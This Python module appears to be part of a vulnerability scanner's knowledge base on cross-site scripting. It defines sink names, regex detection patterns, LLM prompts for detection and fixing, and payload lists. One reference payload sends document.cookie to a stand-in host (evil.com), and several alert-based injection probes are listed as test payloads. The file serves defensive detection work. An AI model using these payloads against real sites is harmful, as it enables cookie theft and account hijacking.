"""XSS 跨站脚本知识库"""
from .base import VulnerabilityPattern

XSS = VulnerabilityPattern(
    vuln_type="Cross-Site Scripting (XSS)",
    severity="High",
    cwe_id="CWE-79",
    description="用户输入未经转义直接输出到HTML页面，攻击者可注入恶意脚本在受害者浏览器中执行。",

    sink_patterns={
        "innerHTML": {"arg_index": 0, "sink_type": "HTML_OUTPUT"},
        "document.write": {"arg_index": 0, "sink_type": "HTML_OUTPUT"},
        "dangerouslySetInnerHTML": {"arg_index": 0, "sink_type": "HTML_OUTPUT"},
        "render_template_string": {"arg_index": "all", "sink_type": "HTML_OUTPUT"},
        "Markup": {"arg_index": 0, "sink_type": "HTML_OUTPUT"},
    },

    patterns=[
        r'\.innerHTML\s*=',
        r'document\.write\s*\(',
        r'dangerouslySetInnerHTML',
        r'render_template_string\s*\(',
        r'Markup\s*\(',
        # Python：f-string 直接拼接 HTML 标签（未转义输出）
        r'f["\']\s*<[a-zA-Z][^>]*>.*\{[^}]+\}',
        # Python：% 格式化拼接 HTML
        r'["\'][^"\']*<[a-zA-Z][^>]*>[^"\']*["\']\s*%\s*\(',
    ],

    detection_prompt="""分析以下代码是否存在 XSS 漏洞：

1. 用户输入 (URL参数、表单、Cookie、WebSocket等) 是否直接输出到 HTML？
2. 输出前是否经过 HTML 实体编码 (如 &lt; &gt; &quot; &amp;)？
3. 是否使用了不安全的输出方式 (innerHTML, document.write)？
4. 是反射型、存储型还是 DOM-based XSS？
5. 是否有 CSP (Content-Security-Policy) 头防护？

如果确认存在 XSS：
- 说明 XSS 类型 (Reflected/Stored/DOM)
- 注入位置 (HTML body / attribute / script tag / event handler)
- 攻击向量示例""",

    fix_prompt="""为以下 XSS 漏洞生成安全修复代码：

要求：
1. 对所有用户输入进行 HTML 上下文感知的输出编码
2. 使用 textContent 替代 innerHTML
3. 使用 DOMPurify 或类似库进行 HTML 净化
4. 设置 Content-Security-Policy 头
5. 给出完整的修复前后对比代码""",

    test_payloads=[
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "'-alert(1)-'",
        "<svg/onload=alert(1)>",
    ],

    reference_payloads=[
        '<script>fetch("http://evil.com?c="+document.cookie)</script>',
        "<img src=x onerror='alert(document.cookie)'>",
        '''<body onload=alert('XSS')>''',
        "';alert(1);//",
    ],

    references=[],
)
